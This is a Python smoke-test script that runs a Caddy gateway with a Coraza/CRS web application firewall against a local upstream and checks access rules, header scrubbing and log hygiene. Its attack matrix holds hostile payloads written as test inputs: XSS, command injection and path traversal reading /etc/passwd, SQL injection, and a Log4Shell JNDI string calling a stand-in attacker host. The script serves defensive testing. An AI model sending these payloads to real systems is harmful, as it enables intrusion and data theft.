#!/usr/bin/env python3
"""Exercise the assembled Caddy, real Coraza/CRS, and an observable upstream.

No mocks replace the gateway. --binary starts a real process on loopback;
--url uses the isolated Docker stack. This is stage-0 HTTP integration, not an
authentication, WebAuthn, TLS, mTLS, recovery or production qualification suite.
"""
from __future__ import annotations

import argparse
from contextlib import ExitStack
from datetime import datetime, timezone
import http.client
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
import json
import os
from pathlib import Path
import socket
import subprocess
import tempfile
import threading
import time
import urllib.parse
import uuid

# The Docker test client copies this file to /smoke.py, where parents[1] does
# not exist. Fall back to the script directory there; that mode always
# receives an explicit --output and never reads repository assets.
_SCRIPT = Path(__file__).resolve()
_DEFAULT_ROOT = _SCRIPT.parents[1] if len(_SCRIPT.parents) > 1 else _SCRIPT.parent
ROOT = Path(os.environ.get("CADDY_ACCESS_ROOT", _DEFAULT_ROOT))
ASSETS = Path(os.environ.get("CADDY_ACCESS_ASSETS_ROOT", _DEFAULT_ROOT))


class Failure(RuntimeError):
    pass


def write_report(path: Path, value: dict) -> None:
    path.parent.mkdir(parents=True, exist_ok=True)
    temporary = path.with_suffix(path.suffix + ".tmp")
    temporary.write_text(json.dumps(value, indent=2) + "\n")
    temporary.replace(path)


def stop_process(process: subprocess.Popen | None) -> None:
    if process is None or process.poll() is not None:
        return
    process.terminate()
    try:
        process.wait(timeout=15)
    except subprocess.TimeoutExpired:
        process.kill()
        process.wait(timeout=5)
        raise Failure("Gateway failed to stop within its shutdown bound")


def request(base: str, path: str, method: str = "GET", headers: dict | None = None,
            body: bytes | None = None, *, docker_network: bool = False) -> tuple[int, dict, bytes]:
    url = urllib.parse.urlsplit(base)
    hosts = ("gateway", "upstream") if docker_network else ("localhost", "127.0.0.1")
    if (url.scheme != "http" or url.hostname not in hosts or url.username is not None
            or url.password is not None or url.path not in ("", "/") or url.query or url.fragment):
        raise Failure("Stage-0 smoke accepts only its explicit local or Compose-service endpoints")
    conn = http.client.HTTPConnection(url.hostname, url.port, timeout=10)
    values = {"User-Agent": "CaddyAccessSmoke/0", "Accept": "application/json"}
    values.update(headers or {})
    try:
        conn.request(method, path, body=body, headers=values)
        response = conn.getresponse()
        return response.status, dict(response.getheaders()), response.read()
    finally:
        conn.close()


def wait_ready(base: str, path: str, process: subprocess.Popen | None = None,
               *, docker_network: bool = False) -> None:
    deadline = time.monotonic() + 30
    while time.monotonic() < deadline:
        if process and process.poll() is not None:
            raise Failure(f"Caddy exited during startup ({process.returncode})")
        try:
            if request(base, path, docker_network=docker_network)[0] == 200:
                return
        except (OSError, http.client.HTTPException):
            pass
        time.sleep(0.1)
    raise Failure(f"Local test endpoint did not become ready: {base}")


def check_routes(config: dict) -> None:
    """Assert real adapted handler order, not textual Caddyfile order."""
    paths = []

    def walk(value: object, chain: list[str]) -> None:
        if isinstance(value, dict):
            current = list(chain)
            for handler in value.get("handle", []):
                name = handler.get("handler", "")
                if name == "subroute":
                    for route in handler.get("routes", []):
                        walk(route, current)
                else:
                    current.append(name)
                    if name == "reverse_proxy":
                        paths.append(list(current))
            for key, item in value.items():
                if key not in ("handle",):
                    walk(item, chain)
        elif isinstance(value, list):
            for item in value:
                walk(item, chain)

    walk(config, [])
    if not paths or any(path != ["waf", "access_guard", "reverse_proxy"] for path in paths):
        raise Failure(f"Unexpected actual proxy handler chains: {paths}")


class Backend:
    def __init__(self) -> None:
        self.count = 0
        self.lock = threading.Lock()
        backend = self

        class Handler(BaseHTTPRequestHandler):
            def do_GET(self) -> None:
                if self.path == "/__test/count":
                    with backend.lock:
                        payload = {"requests": backend.count}
                else:
                    with backend.lock:
                        backend.count += 1
                    payload = {"method": self.command, "path": self.path.split("?", 1)[0],
                               "headers": {k: self.headers.get_all(k) for k in self.headers}}
                data = json.dumps(payload).encode()
                self.send_response(200)
                self.send_header("Content-Type", "application/json")
                self.send_header("Content-Length", str(len(data)))
                self.end_headers()
                if self.command != "HEAD":
                    self.wfile.write(data)

            do_HEAD = do_GET
            do_POST = do_GET

            def log_message(self, *_args: object) -> None:
                pass

        self.server = ThreadingHTTPServer(("127.0.0.1", 0), Handler)
        self.thread = threading.Thread(target=self.server.serve_forever, daemon=True)
        self.thread.start()
        self.url = f"http://127.0.0.1:{self.server.server_port}"

    def close(self) -> None:
        self.server.shutdown()
        self.server.server_close()
        self.thread.join(timeout=2)


def assertions(base: str, control: str, results: list[dict], sentinel: str,
               *, docker_network: bool = False) -> None:
    def count() -> int:
        status, _, payload = request(control, "/__test/count", docker_network=docker_network)
        if status != 200:
            raise Failure("Upstream test counter unavailable")
        return json.loads(payload)["requests"]

    def case(name: str, path: str, expected: set[int], reaches: bool,
             method: str = "GET", headers: dict | None = None,
             body: bytes | None = None) -> bytes:
        before = count()
        status, response_headers, payload = request(base, path, method, headers, body,
                                                    docker_network=docker_network)
        after = count()
        if status not in expected:
            raise Failure(f"{name}: status {status}, expected {sorted(expected)}")
        if after - before != int(reaches):
            raise Failure(f"{name}: unexpected upstream calls {after - before}")
        if status == 401 and response_headers.get("Cache-Control") != "no-store":
            raise Failure(f"{name}: authentication error must not be cached")
        results.append({"name": name, "status": "passed", "http_status": status,
                        "upstream_delta": after - before})
        return payload

    case("public-exact-get", "/public", {200}, True)
    case("public-exact-head", "/public", {200}, True, method="HEAD")
    case("protected-denied", "/private", {401}, False)
    case("public-prefix-not-inherited", "/public/child", {401}, False)
    case("similar-path-denied", "/publicity", {401}, False)
    case("unsafe-method-denied", "/public", {401}, False, method="POST")
    forged = {"X-Access-User": "admin", "X-Auth-Request-User": "admin",
              "Remote-User": "admin", "X-Forwarded-User": "admin"}
    case("forged-identity-cannot-authorize", "/private", {401}, False, headers=forged)
    sent = dict(forged, Authorization="Bearer " + sentinel)
    payload = case("identity-headers-scrubbed", "/public", {200}, True,
                   headers=sent)
    received = {k.lower(): v for k, v in json.loads(payload)["headers"].items()}
    for name in forged:
        if name.lower() in received:
            raise Failure(f"Spoofed header reached upstream: {name}")
    if received.get("authorization") != ["Bearer " + sentinel]:
        raise Failure("Upstream application's Authorization header was unexpectedly changed")
    # CRS also rejects method-override headers before the guard's own scrub.
    case("method-override-rejected-by-crs", "/public", {403}, False,
         headers={"X-HTTP-Method-Override": "DELETE"})
    case("ambiguous-encoded-path-rejected", "/public%2f..%2fprivate", {400, 403}, False)
    case("public-body-rejected", "/public", {400, 403}, False, body=b"x")
    case("waf-enforced-on-public", f"/public?stage0_block=yes&secret={sentinel}", {403}, False)
    case("waf-before-protected-auth", "/private?stage0_block=yes", {403}, False)
    case("embedded-crs-sqli", f"/public?value=%27%20OR%201%3D1%20--&secret={sentinel}",
         {403}, False, headers={"Authorization": "Bearer " + sentinel})
    # CRS attack matrix (paranoia level 1): each payload is blocked before the
    # access decision, on public and protected paths alike, and never reaches
    # the upstream. Legitimate WebAuthn and webhook JSON is covered by the
    # browser E2E, which passes through the same CRS without false positive.
    for name, path, headers in [
        ("crs-xss-query", "/public?q=%3Cscript%3Ealert(document.cookie)%3C%2Fscript%3E", None),
        ("crs-command-injection", "/public?cmd=%3Bcat%20%2Fetc%2Fpasswd", None),
        ("crs-path-traversal-argument", "/public?file=..%2F..%2F..%2F..%2Fetc%2Fpasswd", None),
        ("crs-log4shell-header", "/public", {"User-Agent": "${jndi:ldap://attacker.invalid/a}"}),
        ("crs-sqli-before-protected-auth", "/private?id=1%20UNION%20SELECT%20password%20FROM%20users--", None),
    ]:
        case(name, path, {403}, False, headers=headers)
    case("oversize-body-rejected", "/private", {403, 413}, False, method="POST",
         headers={"Content-Type": "application/octet-stream"}, body=b"x" * 70000)


def main() -> int:
    parser = argparse.ArgumentParser(description=__doc__)
    mode = parser.add_mutually_exclusive_group(required=True)
    mode.add_argument("--binary", type=Path)
    mode.add_argument("--url")
    parser.add_argument("--upstream-control-url")
    parser.add_argument("--docker-network", action="store_true",
                        help="Use only gateway:8080 and upstream:8081 inside the isolated Compose network")
    parser.add_argument("--log-file", type=Path)
    parser.add_argument("--adapted-json", type=Path)
    parser.add_argument("--sentinel-file", type=Path,
                        help="Test runner handoff for a log check performed after Docker requests")
    parser.add_argument("--output", type=Path)
    args = parser.parse_args()
    if args.docker_network and args.binary:
        parser.error("--docker-network requires --url, not --binary")
    output = args.output or ROOT / ".artifacts" / "smoke" / ("process.json" if args.binary else "docker.json")
    report = {"schema_version": 1, "started_at": datetime.now(timezone.utc).isoformat(),
              "mode": "process" if args.binary else "docker", "status": "running", "checks": []}
    write_report(output, report)
    sentinel = "CA_STAGE0_SENTINEL_" + uuid.uuid4().hex
    if args.sentinel_file:
        args.sentinel_file.write_text(sentinel)
    backend = None
    process = None
    log_stream = None
    try:
        if args.docker_network and (args.url != "http://gateway:8080"
                                   or args.upstream_control_url != "http://upstream:8081"):
            raise Failure("Compose mode requires the fixed gateway and upstream service endpoints")
        with tempfile.TemporaryDirectory(prefix="caddy-access-smoke-") as directory, ExitStack() as cleanup:
            cleanup.callback(lambda: stop_process(process))
            temp = Path(directory)
            if args.binary:
                binary = args.binary.resolve()
                modules = subprocess.check_output([str(binary), "list-modules"], text=True)
                for name in ("http.handlers.waf", "http.handlers.access_guard", "http.handlers.reverse_proxy"):
                    if name not in modules.splitlines():
                        raise Failure(f"Assembled module missing: {name}")
                report["checks"].append({"name": "actual-modules-registered", "status": "passed"})
                backend = Backend()
                with socket.socket() as sock:
                    sock.bind(("127.0.0.1", 0))
                    port = sock.getsockname()[1]
                config = temp / "Caddyfile"
                source = (ASSETS / "examples/e2e/Caddyfile").read_text()
                source = source.replace(":8080 {", f"http://127.0.0.1:{port} {{")
                source = source.replace("upstream:8080", backend.url.removeprefix("http://"))
                config.write_text(source)
                adapted = subprocess.check_output([str(binary), "adapt", "--config", str(config),
                                                   "--adapter", "caddyfile"], text=True)
                check_routes(json.loads(adapted))
                report["checks"].append({"name": "adapted-handler-order", "status": "passed"})
                log = temp / "caddy.log"
                log_stream = log.open("w")
                env = dict(os.environ, XDG_DATA_HOME=str(temp / "data"), XDG_CONFIG_HOME=str(temp / "config"))
                process = subprocess.Popen([str(binary), "run", "--config", str(config), "--adapter", "caddyfile"],
                                           stdout=log_stream, stderr=subprocess.STDOUT, env=env)
                base, control = f"http://127.0.0.1:{port}", backend.url
            else:
                if not args.upstream_control_url:
                    raise Failure("Docker mode requires --upstream-control-url")
                base, control, log = args.url, args.upstream_control_url, args.log_file
                if args.adapted_json:
                    check_routes(json.loads(args.adapted_json.read_text()))
                    report["checks"].append({"name": "adapted-handler-order", "status": "passed"})
            wait_ready(base, "/healthz", process, docker_network=args.docker_network)
            assertions(base, control, report["checks"], sentinel, docker_network=args.docker_network)
            if process:
                process.terminate()
                process.wait(timeout=15)
                log_stream.close()
                log_stream = None
            if log and log.exists():
                if sentinel in log.read_text(errors="replace"):
                    raise Failure("A sentinel credential or WAF-denied secret leaked into gateway logs")
                report["checks"].append({"name": "no-sentinel-in-gateway-logs", "status": "passed"})
            elif args.binary:
                raise Failure("Gateway logs unavailable for sentinel verification")
            report["status"] = "passed"
    except (OSError, ValueError, Failure, subprocess.SubprocessError, http.client.HTTPException) as exc:
        report["status"] = "failed"
        report["reason"] = str(exc)
        print(f"FAIL: {exc}")
    finally:
        if process and process.poll() is None:
            process.terminate()
            try:
                process.wait(timeout=5)
            except subprocess.TimeoutExpired:
                process.kill()
                process.wait(timeout=5)
        if log_stream:
            log_stream.close()
        if backend:
            backend.close()
        report["finished_at"] = datetime.now(timezone.utc).isoformat()
        write_report(output, report)
    print(f"{report['status'].upper()}: {len(report['checks'])} checks; evidence {output}")
    return 0 if report["status"] == "passed" else 1


if __name__ == "__main__":
    raise SystemExit(main())
